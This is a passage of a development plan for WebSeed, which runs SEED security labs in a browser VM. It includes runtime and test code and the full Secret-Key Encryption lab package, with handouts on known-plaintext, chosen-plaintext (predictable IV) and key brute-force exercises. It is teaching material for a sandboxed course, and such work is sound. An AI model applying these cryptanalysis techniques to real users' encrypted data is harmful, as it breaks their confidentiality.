  test("a lab boots with its bundle, sets up, and runs checks", async () => {
    const m = await startLab(lab);
    try {
      assert.equal(m.setup.exitCode, 0, m.setup.stdout + m.setup.stderr);
      assert.equal(await sh(m.vm, "cat ~/lab/hello.txt", { user: "seed" }), "Hello from the fixture lab.\n");
      assert.equal((await sh(m.vm, "/opt/seed/run/hello/hello")).trim(), "hello from a prebuilt program");
      assert.match(await sh(m.vm, "ss -Hltn"), /10\.9\.0\.99:7777/);
      const before = await runCheck(m, "01");
      assert.equal(before.passed, false);
      assert.match(before.hint, /answer\.txt/);
      await sh(m.vm, "echo 42 > ~/lab/answer.txt", { user: "seed" });
      const after = await runCheck(m, "01");
      assert.equal(after.passed, true);
      assert.equal(after.hint, "hello: passed");
    } finally {
      await m.close();
    }
  });
});
```

- [ ] **Step 2: Run it to see it fail**

Run: `node --test test/vm/lab-runtime.test.ts`
Expected: FAIL, cannot find module `../../src/vm/lab.ts`.

- [ ] **Step 3: Implement the runtime**

`src/vm/lab.ts`:

```ts
// Runs a lab package in unkernel under Node as the site runs it in the
// browser: the bundle mounted read-only at /opt/seed/lab, setup.sh as root at
// boot, and checks as root with a 30 s limit (spec 4 and 8.5).
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, readFileSync, readdirSync, rmSync, statSync, writeFileSync } from "node:fs";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, relative, sep } from "node:path";
import { nodeFs } from "unkernel/node";
import { bundleToTree, makeBundle } from "../lab/bundle.ts";
import { byPath, type Lab, type LabFile } from "../lab/load.ts";
import { OUT, diskPath } from "../paths.ts";
import { bootVm, newDataDisk, run, stream, type RunResult, type Vm } from "./boot.ts";

export const PREBUILT_DIR = join(OUT, "prebuilt");

export interface LabVm extends Vm {
  lab: Lab;
  /** The setup.sh run at boot. */
  setup: RunResult;
  /** The data disk image. A temporary one is deleted by close(). */
  dataDisk: string;
  /** Syncs the data disk, stops the machine, and deletes a temporary data disk. */
  close(): Promise<void>;
}

export interface CheckResult {
  passed: boolean;
  /** The first 20 lines of the check's output. */
  hint: string;
  ms: number;
}

function filesUnder(dir: string, base = dir): LabFile[] {
  return readdirSync(dir, { withFileTypes: true }).flatMap((e) => {
    const full = join(dir, e.name);
    return e.isDirectory()
      ? filesUnder(full, base)
      : [{ path: relative(base, full).split(sep).join("/"), data: new Uint8Array(readFileSync(full)) }];
  });
}

const hasBuild = (lab: Lab) => lab.files.some((f) => f.path === "build.sh");

export function prebuiltStamp(lab: Lab): string {
  const h = createHash("sha256");
  const disk = statSync(diskPath());
  h.update(`disk ${disk.size} ${disk.mtimeMs}\n`);
  for (const f of lab.files) {
    if (f.path !== "build.sh" && !/^(service|files)\//.test(f.path)) continue;
    h.update(`${f.path} ${f.data.length}\n`);
    h.update(f.data);
  }
  return h.digest("hex");
}

/** Runs the lab's build.sh in a build guest into out/prebuilt/<id>/, unless that is up to date. */
export async function buildPrebuilt(lab: Lab, { force = false } = {}): Promise<"built" | "up to date" | "none"> {
  if (!hasBuild(lab)) return "none";
  const dir = join(PREBUILT_DIR, lab.manifest.id);
  const stampFile = join(dir, ".stamp");
  const stamp = prebuiltStamp(lab);
  if (!force && existsSync(stampFile) && readFileSync(stampFile, "utf8") === stamp) return "up to date";
  rmSync(dir, { recursive: true, force: true });
  mkdirSync(dir, { recursive: true });
  const m = await bootVm({
    memoryMiB: 1024,
    cpus: 2,
    mounts: { "/opt/seed/lab-src": { fs: nodeFs(lab.dir), readOnly: true }, "/opt/seed/out": nodeFs(dir) },
  });
  try {
    const code = await stream(m.vm, "bash", ["/opt/seed/lab-src/build.sh", "/opt/seed/out"]);
    if (code !== 0) throw new Error(`${lab.manifest.id}: build.sh failed (exit ${code})`);
    await m.vm.sync({ timeout: 60_000 });
  } finally {
    await m.stop();
  }
  writeFileSync(stampFile, stamp);
  return "built";
}

/** The files build.sh made, for the bundle's prebuilt/. */
export function prebuiltFiles(lab: Lab): LabFile[] {
  if (!hasBuild(lab)) return [];
  const dir = join(PREBUILT_DIR, lab.manifest.id);
  const stampFile = join(dir, ".stamp");
  if (!existsSync(stampFile) || readFileSync(stampFile, "utf8") !== prebuiltStamp(lab)) {
    throw new Error(`${dir} is missing or out of date: run "npm run labs:build"`);
  }
  return filesUnder(dir).filter((f) => f.path !== ".stamp").sort(byPath);
}

export function runSetup(m: Vm): Promise<RunResult> {
  return run(m.vm, "bash /opt/seed/lab/setup.sh", { timeoutMs: 120_000 });
}

export async function runCheck(m: Vm, id: string): Promise<CheckResult> {
  const t0 = performance.now();
  const r = await m.vm.exec("bash", [`/opt/seed/lab/checks/${id}.sh`], { user: "root", signal: AbortSignal.timeout(30_000) });
  const hint = `${r.stdout}${r.stderr}`.split("\n").slice(0, 20).join("\n").trim();
  return { passed: r.exitCode === 0, hint, ms: performance.now() - t0 };
}

/** Boots the lab as the page does: its bundle mounted, then setup.sh. */
export async function startLab(lab: Lab, opts: { dataDisk?: string } = {}): Promise<LabVm> {
  const bundle = makeBundle(lab, prebuiltFiles(lab));
  let temp: string | undefined;
  let dataDisk = opts.dataDisk;
  if (!dataDisk) {
    temp = await mkdtemp(join(tmpdir(), `webseed-${lab.manifest.id}-`));
    dataDisk = join(temp, "data.img");
  }
  if (!existsSync(dataDisk)) await newDataDisk(dataDisk);
  const m = await bootVm({
    memoryMiB: lab.manifest.vm.memoryMiB,
    cpus: lab.manifest.vm.cpus,
    dataDisk,
    mounts: { "/opt/seed/lab": { fs: bundleToTree(bundle), readOnly: true } },
  });
  const close = async () => {
    try {
      await m.vm.sync({ timeout: 30_000 }).catch(() => false);
    } finally {
      await m.stop();
      if (temp) await rm(temp, { recursive: true, force: true });
    }
  };
  try {
    const setup = await runSetup(m);
    return { ...m, lab, setup, dataDisk, close };
  } catch (e) {
    await close();
    throw e;
  }
}
```

`scripts/build-labs.ts`:

```ts
// Builds every lab's prebuilt programs (build.sh) into out/prebuilt/<id>/,
// inside unkernel. Usage: node scripts/build-labs.ts [--force] [id...]
import { loadLabs } from "../src/lab/load.ts";
import { buildPrebuilt } from "../src/vm/lab.ts";

const args = process.argv.slice(2);
const force = args.includes("--force");
const ids = args.filter((a) => !a.startsWith("--"));
for (const lab of await loadLabs()) {
  if (ids.length > 0 && !ids.includes(lab.manifest.id)) continue;
  const t0 = performance.now();
  const result = await buildPrebuilt(lab, { force });
  console.log(`${lab.manifest.id}: ${result} (${((performance.now() - t0) / 1000).toFixed(1)} s)`);
}
```

- [ ] **Step 4: Run the runtime test**

Run: `node --test test/vm/lab-runtime.test.ts`
Expected: 2 tests pass.

- [ ] **Step 5: Write the generic smoke test**

`test/vm/labs-smoke.test.ts`. Spec section 13's lab smoke checks, for every lab in `labs/`. Until Task 9 adds a lab it defines no tests.

```ts
import { describe, test } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { loadLabs } from "../../src/lab/load.ts";
import { sh } from "../../src/vm/boot.ts";
import { runCheck, runSetup, startLab } from "../../src/vm/lab.ts";

for (const lab of await loadLabs()) {
  const { id, terminals, tasks } = lab.manifest;
  describe(`lab ${id}`, { timeout: 1_800_000 }, () => {
    test("sets up twice, and again after a restart; every check fails on a fresh lab", async () => {
      const dir = await mkdtemp(join(tmpdir(), `webseed-smoke-${id}-`));
      const data = join(dir, "data.img");
      try {
        let m = await startLab(lab, { dataDisk: data });
        try {
          assert.equal(m.setup.exitCode, 0, `setup.sh failed:\n${m.setup.stdout}${m.setup.stderr}`);
          await sh(m.vm, 'for f in /opt/seed/lab/setup.sh /opt/seed/lab/checks/*.sh /opt/seed/lab/lib/*.sh; do [ ! -e "$f" ] || bash -n "$f"; done');
          assert.equal((await sh(m.vm, "stat -c %U /home/seed/lab")).trim(), "seed");
          for (const t of terminals) if (t.host) await sh(m.vm, `test -e /run/netns/${t.host}`);
          for (const task of tasks.filter((t) => t.check)) {
            const r = await runCheck(m, task.id);
            assert.equal(r.passed, false, `check ${task.id} passed on a fresh lab: ${r.hint}`);
            assert.notEqual(r.hint, "", `check ${task.id} gives no hint`);
          }
          await sh(m.vm, "touch /home/seed/lab/.smoke-marker");
          const again = await runSetup(m);
          assert.equal(again.exitCode, 0, `setup.sh failed the second time:\n${again.stdout}${again.stderr}`);
        } finally {
          await m.close();
        }
        m = await startLab(lab, { dataDisk: data });
        try {
          assert.equal(m.setup.exitCode, 0, `setup.sh failed after a restart:\n${m.setup.stdout}${m.setup.stderr}`);
          await sh(m.vm, "test -e /home/seed/lab/.smoke-marker");
        } finally {
          await m.close();
        }
      } finally {
        await rm(dir, { recursive: true, force: true });
      }
    });
  });
}
```

- [ ] **Step 6: Run the smoke test (no labs yet) and the type check**

Run: `node --test test/vm/labs-smoke.test.ts && npm run typecheck`
Expected: 0 tests, and the run succeeds. `tsc` exits 0.

- [ ] **Step 7: Commit**

```bash
git add src/vm/lab.ts scripts/build-labs.ts test/vm/lab-runtime.test.ts test/vm/labs-smoke.test.ts
git commit -m "feat: run lab packages in unkernel, with prebuilt servers and smoke tests

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 9: Lab: Secret-Key Encryption

**Files:**
- Create in `labs/secret-key-encryption/`: `lab.json`, `intro.md`, `setup.sh`, `build.sh`, `checks/03.sh`, `checks/07.sh`, and `tasks/01-frequency-analysis.md` through `tasks/07-crypto-library.md`.
- Create from SEED: the files `files/ciphertext.txt`, `files/freq.py`, `files/pic_original.bmp`, `files/sample_code.py` and `files/words.txt`, and the directory `service/encryption_oracle/` (`Makefile`, `server.cpp`, `known_iv.cpp`, `evp-encrypt.hpp`, `utils.hpp`).
- Create: `files/pic_shapes.bmp` (WebSeed's own picture), `labs/README.md`.
- Test: `test/vm/lab-secret-key-encryption.test.ts`

**Interfaces:**
- Consumes: `loadLab`, `LABS_DIR` (Task 3); `startLab`, `LabVm` (Task 8); `sh`, `run` (Task 4); `seed_*` helpers and `seedview` (Task 5).
- The oracle runs from `/opt/seed/run/oracle/` and is logged to `/var/log/seed/oracle.log`. It listens on `0.0.0.0:3000`, and `10.9.0.80` is on `seed0`.

- [ ] **Step 1: Import SEED's files at the pinned commit**

```bash
SEED=https://raw.githubusercontent.com/seed-labs/seed-labs/8b961448e7929ff175ded62d9b557a3dcb9c9510
S=category-crypto/Crypto_Encryption/Labsetup-arm
L=labs/secret-key-encryption
mkdir -p $L/files $L/service/encryption_oracle $L/checks $L/tasks
for f in ciphertext.txt freq.py pic_original.bmp sample_code.py words.txt; do
  curl -fsSL "$SEED/$S/Files/$f" -o "$L/files/$f"
done
for f in Makefile server.cpp known_iv.cpp evp-encrypt.hpp utils.hpp; do
  curl -fsSL "$SEED/$S/encryption_oracle/$f" -o "$L/service/encryption_oracle/$f"
done
ls -l $L/files $L/service/encryption_oracle
```

Expected sizes: `ciphertext.txt` 4759, `freq.py` 786, `pic_original.bmp` 184974, `sample_code.py` 464, `words.txt` 206662, `Makefile` 288, `server.cpp` 3391, `known_iv.cpp` 1368, `evp-encrypt.hpp` 2485, `utils.hpp` 615.

- [ ] **Step 2: Fix the oracle's `execl` call**

In `service/encryption_oracle/server.cpp`, replace the line

```cpp
            execl(programs[server_idx].binary, programs[server_idx].binary);
```

with

```cpp
            /* WebSeed: execl's argument list must end with a null pointer. */
            execl(programs[server_idx].binary, programs[server_idx].binary, (char *)NULL);
```

- [ ] **Step 3: Make WebSeed's second picture**

```bash
node -e '
const fs = require("node:fs");
const w = 256, h = 128, row = w * 3;
const px = Buffer.alloc(row * h, 0xff);
const rect = (x0, y0, x1, y1, [r, g, b]) => {
  for (let y = y0; y < y1; y++) for (let x = x0; x < x1; x++) {
    const i = (h - 1 - y) * row + x * 3;
    px[i] = b; px[i + 1] = g; px[i + 2] = r;
  }
};
rect(16, 16, 112, 112, [200, 30, 30]);
rect(136, 24, 240, 56, [30, 90, 200]);
rect(136, 72, 240, 104, [40, 160, 60]);
const hd = Buffer.alloc(54);
hd.write("BM", 0, "latin1"); hd.writeUInt32LE(54 + px.length, 2); hd.writeUInt32LE(54, 10);
hd.writeUInt32LE(40, 14); hd.writeInt32LE(w, 18); hd.writeInt32LE(h, 22); hd.writeUInt16LE(1, 26);
hd.writeUInt16LE(24, 28); hd.writeUInt32LE(px.length, 34); hd.writeInt32LE(2835, 38); hd.writeInt32LE(2835, 42);
fs.writeFileSync("labs/secret-key-encryption/files/pic_shapes.bmp", Buffer.concat([hd, px]));
'
```

Expected: `pic_shapes.bmp` is 98358 bytes. It shows a red square, a blue bar and a green bar on white.

- [ ] **Step 4: Write `labs/README.md`**

```markdown
# Lab packages

Each directory is one lab (spec section 6). The labs are adapted from [SEED Labs](https://seedsecuritylabs.org/) by Wenliang Du, licensed under [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/), and these adaptations are under the same licence.

Files in `files/` and `service/` come from <https://github.com/seed-labs/seed-labs> at commit `8b961448e7929ff175ded62d9b557a3dcb9c9510` (the `Labsetup-arm` directory of each lab). Changes made for WebSeed are marked with `WebSeed:` comments. The task instructions in `tasks/` and `intro.md` are adapted from SEED's handouts.

`secret-key-encryption/files/pic_shapes.bmp` is WebSeed's own.
```

- [ ] **Step 5: Write `lab.json`, `build.sh`, `setup.sh` and the checks**

`labs/secret-key-encryption/lab.json`:

```json
{
  "id": "secret-key-encryption",
  "title": "Secret-Key Encryption Lab",
  "category": "crypto",
  "status": "faithful",
  "seed": "https://seedsecuritylabs.org/Labs_20.04/Crypto/Crypto_Encryption/",
  "vm": { "memoryMiB": 512, "cpus": 2, "browser": false },
  "terminals": [{ "label": "seed@VM" }, { "label": "seed@VM (2)" }],
  "tasks": [
    { "id": "01", "title": "Frequency analysis", "check": false },
    { "id": "02", "title": "Encryption using different ciphers and modes", "check": false },
    { "id": "03", "title": "Encryption mode: ECB vs. CBC", "check": true },
    { "id": "04", "title": "Padding", "check": false },
    { "id": "05", "title": "Error propagation: corrupted cipher text", "check": false },
    { "id": "06", "title": "Initial vector (IV) and common mistakes", "check": false },
    { "id": "07", "title": "Programming using the crypto library", "check": true }
  ]
}
```

`labs/secret-key-encryption/build.sh`:

```bash
#!/bin/bash
# Builds SEED's encryption oracle (service/encryption_oracle) into $1.
set -euo pipefail
tmp=$(mktemp -d)
cp -R /opt/seed/lab-src/service/encryption_oracle/. "$tmp/"
make -C "$tmp"
install -m 0755 "$tmp/build/server" "$1/oracle-server"
install -m 0755 "$tmp/build/known_iv" "$1/known_iv"
```

`labs/secret-key-encryption/setup.sh`:

```bash
#!/bin/bash
# Secret-Key Encryption: the student's files, and SEED's encryption oracle for
# Task 6.3 at its handout address, 10.9.0.80, port 3000.
set -euo pipefail
. /usr/local/lib/seed/lab.sh
seed_lab_files
seed_install /opt/seed/lab/prebuilt/oracle-server /opt/seed/run/oracle/server
seed_install /opt/seed/lab/prebuilt/known_iv /opt/seed/run/oracle/known_iv
seed_addr 10.9.0.80/24
seed_daemon oracle - /opt/seed/run/oracle ./server
seed_wait_tcp - 3000
```

`labs/secret-key-encryption/checks/03.sh`:

```bash
#!/bin/bash
# Passes when ~/lab holds at least two pictures made from pic_original.bmp by
# encryption: its 54-byte header, followed by a body that differs from the original's.
orig=/opt/seed/lab/files/pic_original.bmp
header=$(head -c 54 "$orig" | sha256sum)
body=$(tail -c +55 "$orig" | sha256sum)
found=0
while IFS= read -r -d '' f; do
	[ "$(head -c 54 "$f" | sha256sum)" = "$header" ] || continue
	[ "$(tail -c +55 "$f" | sha256sum)" != "$body" ] || continue
	found=$((found + 1))
done < <(find /home/seed/lab -type f -name '*.bmp' -print0)
if [ "$found" -ge 2 ]; then
	echo "Found $found encrypted pictures with the original header."
	exit 0
fi
echo "Found $found of 2. Encrypt pic_original.bmp with ECB and with CBC, then put the"
echo "original 54-byte header in front of each encrypted body (see the task)."
exit 1
```

`labs/secret-key-encryption/checks/07.sh`:

```bash
#!/bin/bash
# Passes when ~/lab/task7-key.txt holds the key that encrypted the message.
# Only the key's SHA-256 is here, so reading this file does not give it away.
want=2fb59fa38a6a9d2e5a62199fd30b833448bcbf89ea35e28fd3c4b94994d5f900
file=/home/seed/lab/task7-key.txt
if [ ! -f "$file" ]; then
	echo "Write the key you find into ~/lab/task7-key.txt (the word, with or without its # padding)."
	exit 1
fi
key=$(tr -d ' \r\n' <"$file" | sed 's/#*$//')
if [ "$(printf '%s' "$key" | sha256sum | cut -d' ' -f1)" = "$want" ]; then
	echo "That is the key."
	exit 0
fi
echo "\"$key\" is not the key. Check that your program pads each word with # to 16 bytes."
exit 1
```

- [ ] **Step 6: Write `intro.md` and the task files**

`labs/secret-key-encryption/intro.md`:

~~~~markdown
In this lab you work with secret-key encryption. You break a substitution cipher with frequency analysis and encrypt files with different ciphers and modes. You also see what goes wrong when padding, corrupted ciphertext and initial vectors (IVs) are handled badly. The last task uses OpenSSL's crypto library from C.

Your files are in `~/lab` (`/home/seed/lab`): `ciphertext.txt`, `freq.py`, `pic_original.bmp`, `pic_shapes.bmp`, `sample_code.py` and `words.txt`. Everything you need is installed. The machine has no Internet access.

> **Differs from SEED:** this machine has no desktop. Show pictures in the terminal with `seedview FILE.bmp`, and change bytes with `xxd`, `dd` or Python instead of the bless hex editor. The encryption oracle for Task 6.3 is already running at `10.9.0.80`, so there is no container to start. `pic_shapes.bmp` is an extra picture for Task 3.
~~~~

`labs/secret-key-encryption/tasks/01-frequency-analysis.md`:

~~~~markdown
`ciphertext.txt` was encrypted with a monoalphabetic substitution cipher. Every letter of the original English article was replaced by another letter, always the same one. Your job is to recover the article by frequency analysis.

SEED simplified the article before encrypting it. Upper-case letters became lower case, and punctuation and numbers were removed. Spaces and line breaks were kept, so you can still see where words start and end. The key is a permutation of the alphabet, made like this:

```python
import random
s = "abcdefghijklmnopqrstuvwxyz"
key = "".join(random.sample(s, len(s)))
```

The encryption replaced only letters:

```
$ tr 'abcdefghijklmnopqrstuvwxyz' 'sxtrwinqbedpvgkfmalhyuojzc' < plaintext.txt > ciphertext.txt
```

That key is an example, not the one used for `ciphertext.txt`.

`freq.py` prints the most common single letters, two-letter sequences (bigrams) and three-letter sequences (trigrams) in `ciphertext.txt`:

```
$ cd ~/lab
$ ./freq.py
```

Compare them with the frequencies of English text. Wikipedia's pages on [frequency analysis](https://en.wikipedia.org/wiki/Frequency_analysis), [bigrams](https://en.wikipedia.org/wiki/Bigram) and [trigrams](https://en.wikipedia.org/wiki/Trigram) list them; open them in your own browser. Once you know some letters, replace them with their plaintext in upper case, so you can tell decrypted letters from encrypted ones. For example, this replaces `a`, `e` and `t` with `X`, `G` and `E`:

```
$ tr 'aet' 'XGE' < in.txt > out.txt
```

Report the key and the plaintext you found, and how you found them.
~~~~

`labs/secret-key-encryption/tasks/02-ciphers-and-modes.md`:

~~~~markdown
Encrypt and decrypt files with `openssl enc`:

```
$ openssl enc -ciphertype -e -in plain.txt -out cipher.bin \
      -K 00112233445566778889aabbccddeeff \
      -iv 0102030405060708
```

Replace `-ciphertype` with a cipher and mode, such as `-aes-128-cbc`, `-bf-cbc` or `-aes-128-cfb`. Try at least three. `openssl enc -list` lists the ciphers, and `openssl enc -help` lists the options. Common options:

- `-in FILE`, `-out FILE`: the input and output files
- `-e`, `-d`: encrypt, decrypt
- `-K KEY`, `-iv IV`: the key and the IV, in hex
- `-p`, `-P`: print the key and IV (`-P` then exits)

> **Differs from SEED:** OpenSSL 3.5 provides old ciphers such as Blowfish (`-bf-cbc`) only through its legacy provider. Add `-provider legacy -provider default` to use them.
~~~~

`labs/secret-key-encryption/tasks/03-ecb-vs-cbc.md`:

~~~~markdown
`pic_original.bmp` is a simple picture. Encrypt it with ECB (Electronic Code Book) mode and with CBC (Cipher Block Chaining) mode, then:

1. Treat each encrypted file as a picture. The first 54 bytes of a BMP file are its header, which must be valid for the file to show as a picture, so put the original header in front of the encrypted body. These commands take the header from `p1.bmp` and the data after it from `p2.bmp`, and join them:

   ```
   $ head -c 54 p1.bmp > header
   $ tail -c +55 p2.bmp > body
   $ cat header body > new.bmp
   ```

2. Show each encrypted picture with `seedview` next to the original. A wider terminal shows more detail.

   ```
   $ seedview pic_original.bmp
   $ seedview new.bmp
   ```

   Can you learn anything about the original picture from each encrypted one? Explain what you see.

Repeat the experiment with another picture. `pic_shapes.bmp` is one you can use.

**Check:** passes when `~/lab` holds at least two pictures made from `pic_original.bmp` this way, for example one for ECB and one for CBC.

> **Differs from SEED:** SEED shows pictures with the image viewer `eog` and edits headers with the bless hex editor. Here `seedview` shows pictures in the terminal, and the commands above replace the header.
~~~~

`labs/secret-key-encryption/tasks/04-padding.md`:

~~~~markdown
Block ciphers need padding when the plaintext is not a multiple of the block size. The PKCS#5 padding scheme is widely used; Chapter 21.4 of the SEED book describes it.

1. Encrypt a file with ECB, CBC, CFB and OFB modes, with any cipher. Which modes use padding, and which do not? For those that do not, explain why.

2. Create three files of 5, 10 and 16 bytes. `echo -n` adds no newline, so this file is 5 bytes long:

   ```
   $ echo -n "12345" > f1.txt
   ```

   Encrypt each with `openssl enc -aes-128-cbc -e`, and report the sizes of the encrypted files.

   To see the padding, decrypt them with `openssl enc -aes-128-cbc -d -nopad`. `-nopad` keeps the padding that decryption normally removes. Padding bytes are often not printable, so show them in hex:

   ```
   $ hexdump -C p1.txt
   00000000  31 32 33 34 35 36 37 38  39 49 4a 4b 4c 0a        |123456789IJKL.|
   $ xxd p1.txt
   00000000: 3132 3334 3536 3738 3949 4a4b 4c0a            123456789IJKL.
   ```

   What padding was added to each file?
~~~~

`labs/secret-key-encryption/tasks/05-error-propagation.md`:

~~~~markdown
To see how an error spreads in each mode:

1. Create a text file at least 1000 bytes long.
2. Encrypt it with AES-128.
3. Corrupt one bit of the 55th byte of the encrypted file.
4. Decrypt the corrupted file with the correct key and IV.

How much of the plaintext can you recover if the mode is ECB, CBC, CFB or OFB? Answer before you try it, then check your answer and explain the results.

One way to flip a bit without a hex editor: this flips the lowest bit of byte 55 (offset 54) of `cipher.bin`.

```
$ python3 -c '
import sys
data = bytearray(open(sys.argv[1], "rb").read())
data[54] ^= 0x01
open(sys.argv[1], "wb").write(data)
' cipher.bin
```

> **Differs from SEED:** SEED suggests the bless hex editor for step 3.
~~~~

`labs/secret-key-encryption/tasks/06-initial-vector.md`:

~~~~markdown
Most modes need an initial vector (IV). If IVs are chosen carelessly, data encrypted with a strong cipher and mode can still be insecure. Chapter 21.5 of the SEED book explains this task in detail.

### Task 6.1: IV experiment

An IV must never be reused with the same key. Encrypt the same plaintext (1) with two different IVs and (2) with the same IV. What do you observe? Explain why an IV must be unique.

### Task 6.2: Common mistake: using the same IV

One may argue that reusing an IV is safe if the plaintext never repeats. Take Output Feedback (OFB) mode. An attacker has a plaintext P1 and its ciphertext C1. Can they decrypt other messages if the IV is always the same? Find P2 from these values:

```
Plaintext  (P1): This is a known message!
Ciphertext (C1): a469b1c502c1cab966965e50425438e1bb1b5f9037a4c159
Plaintext  (P2): (unknown to you)
Ciphertext (C2): bf73bcd3509299d566c35b5d450337e1bb175f903fafc159
```

If CFB (Cipher Feedback) mode replaced OFB, how much of P2 could be revealed? You only need to answer the question.

This is a known-plaintext attack: the attacker has a plaintext and its ciphertext. A scheme that reveals further secrets this way is not secure. `sample_code.py` shows how to XOR ASCII and hex strings in Python; read it, and run it with `./sample_code.py`.

### Task 6.3: Common mistake: using a predictable IV

For many schemes, IVs must also be unpredictable. Bob has just sent an encrypted message, and Eve knows it is either `Yes` or `No`. Eve can see the ciphertext and the IV, but AES is strong, so she cannot tell which. Bob, though, uses predictable IVs, and Eve knows the next one.

A good cipher must also withstand a chosen-plaintext attack, where the attacker can get the ciphertext of any plaintext they choose. Bob will encrypt any plaintext Eve gives him, with a new IV each time, but his IVs are predictable. Construct a message, have Bob encrypt it, and use the result to find out whether Bob's message is Yes or No.

An encryption oracle plays Bob, with 128-bit AES in CBC mode:

```
$ nc 10.9.0.80 3000
Bob's secret message is either "Yes" or "No", without quotations.
Bob's ciphertex: 54601f27c6605da997865f62765117ce
The IV used    : d27d724f59a84d9b61c0f2883efa7bbc

Next IV        : d34c739f59a84d9b61c0f2883efa7bbc
Your plaintext : 11223344aabbccdd
Your ciphertext: 05291d3169b2921f08fe34449ddc3611

Next IV        : cd9f1ee659a84d9b61c0f2883efa7bbc
Your plaintext : <your input>
```

After showing the next IV, the oracle asks for a plaintext in hex, encrypts it with that IV, and prints the ciphertext. The IV changes each time, but predictably; to keep the task simple, the oracle prints it. Press Ctrl+C to leave.

Further reading: <https://defuse.ca/cbcmodeiv.htm>. What IVs need depends on the scheme. You are safe if you always use a new IV for each encryption, from a good random number generator, so that attackers cannot predict it.

> **Differs from SEED:** the oracle is already running. There is no container to start.
~~~~

`labs/secret-key-encryption/tasks/07-crypto-library.md`:

~~~~markdown
This task is for students who program. Check whether your course requires it.

You are given a plaintext and its ciphertext, and must find the key. You know that:

- the cipher is `aes-128-cbc`
- the key is an English word shorter than 16 characters, padded with `#` (hex 0x23) to 16 bytes (128 bits)

Write a program that finds the key. `~/lab/words.txt` is an English word list you can use.

```
Plaintext (21 characters): This is a top secret.
Ciphertext (hex): 764aa26b55a4da654df6b19e4bce00f4ed05e09346fb0e762583cb7da2ac93a2
IV (hex):         aabbccddeeff00998877665544332211
```

Notes:

- If you keep the plaintext in a file, check that it is 21 bytes long: editors may add a newline. `echo -n` does not: `echo -n "This is a top secret." > file`.
- Write your own program that calls the crypto library. Using the `openssl` command does not count. OpenSSL's manual page [EVP_EncryptInit](https://docs.openssl.org/3.5/man3/EVP_EncryptInit/) has example code.
- Link with `-lcrypto`: `gcc -o myenc myenc.c -lcrypto`.

**Check:** passes when `~/lab/task7-key.txt` holds the key you found: the word, with or without its `#` padding.
~~~~

- [ ] **Step 7: Write the lab test**

`test/vm/lab-secret-key-encryption.test.ts`:

```ts
import { describe, test, before, after } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { LABS_DIR, loadLab } from "../../src/lab/load.ts";
import { run, sh } from "../../src/vm/boot.ts";
import { startLab, type LabVm } from "../../src/vm/lab.ts";

const K = "-K 00112233445566778889aabbccddeeff -iv 0102030405060708";

describe("Secret-Key Encryption lab", { timeout: 900_000 }, () => {
  let m: LabVm;
  before(async () => {
    m = await startLab(await loadLab(join(LABS_DIR, "secret-key-encryption")));
    assert.equal(m.setup.exitCode, 0, m.setup.stdout + m.setup.stderr);
  });
  after(async () => {
    await m?.close();
  });

  test("the student's files are there, and SEED's programs run", async () => {
    assert.equal(await sh(m.vm, "cd ~/lab && ls", { user: "seed" }), "ciphertext.txt\nfreq.py\npic_original.bmp\npic_shapes.bmp\nsample_code.py\nwords.txt\n");
    assert.match(await sh(m.vm, "cd ~/lab && ./freq.py", { user: "seed", timeoutMs: 120_000 }), /1-gram \(top 20\):/);
    assert.match(await sh(m.vm, "cd ~/lab && ./sample_code.py", { user: "seed" }), /^[0-9a-f]+\n/);
  });

  test("seedview shows both pictures", async () => {
    assert.match(await sh(m.vm, "seedview ~/lab/pic_original.bmp 80 | head -n 2", { user: "seed" }), /\x1b\[38;2;\d+;\d+;\d+m\x1b\[48;2;\d+;\d+;\d+m▀/);
    await sh(m.vm, "seedview ~/lab/pic_shapes.bmp 64 > /dev/null", { user: "seed" });
  });

  test("openssl has the ciphers the tasks use, and Blowfish needs the legacy provider", async () => {
    await sh(m.vm, [
      "cd /tmp && echo 'some plain text for the tasks' > plain.txt",
      `for c in aes-128-ecb aes-128-cbc aes-128-cfb aes-128-ofb; do openssl enc -$c -e -in plain.txt -out $c.bin ${K}; done`,
      `openssl enc -aes-128-cbc -d -nopad -in aes-128-cbc.bin -out nopad.txt ${K}`,
      `openssl enc -bf-cbc -provider legacy -provider default -e -in plain.txt -out bf.bin ${K}`,
    ].join(" && "), { user: "seed" });
    const noLegacy = await run(m.vm, `cd /tmp && openssl enc -bf-cbc -e -in plain.txt -out bf2.bin ${K}`, { user: "seed" });
    assert.notEqual(noLegacy.exitCode, 0, "Task 2's note says -bf-cbc needs the legacy provider");
  });

  test("the encryption oracle answers at 10.9.0.80:3000", async () => {
    const r = await run(m.vm, "{ printf '11223344aabbccdd\\n'; sleep 5; } | timeout 20 nc 10.9.0.80 3000", { user: "seed", timeoutMs: 60_000 });
    assert.match(r.stdout, /Bob's secret message is either "Yes" or "No"/);
    assert.match(r.stdout, /Your ciphertext: [0-9a-f]{32}/);
  });
});
```

- [ ] **Step 8: Build, then run the content, smoke and lab tests**

```bash
npm test
node scripts/build-labs.ts secret-key-encryption
node --test test/vm/labs-smoke.test.ts test/vm/lab-secret-key-encryption.test.ts
```

Expected:
- `npm test` passes, and the content test now loads the lab.
- `build-labs` prints `secret-key-encryption: built (...)`.
- The smoke test passes. Each check failing on a fresh lab shows its hint.
- 4 lab tests pass. If the Blowfish assertion fails, OpenSSL in Debian 13 does not need the legacy provider: remove the "Differs from SEED" box from Task 2 and drop that assertion. Do not keep a false claim.

- [ ] **Step 9: Commit**

```bash
git add labs/README.md labs/secret-key-encryption test/vm/lab-secret-key-encryption.test.ts
git commit -m "feat: pilot lab Secret-Key Encryption

Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>"
```

---

### Task 10: Lab: Buffer Overflow (ARM64)

**Files:**
- Create in `labs/buffer-overflow-arm64/`: `lab.json`, `intro.md`, `setup.sh`, `build.sh`, `lib/check-server.sh`, `checks/02.sh` through `checks/05.sh`, and `tasks/01-shellcode.md` through `tasks/07-countermeasures.md`.
- Create from SEED's `Labsetup-arm`: `files/shellcode/` (`Makefile`, `README.md`, `call_shellcode.c`, `convert.py`, `shellcode_64.py`), `files/attack-code/exploit.py`, and `files/server-code/` (`Makefile`, `server.c`, `stack.c`).
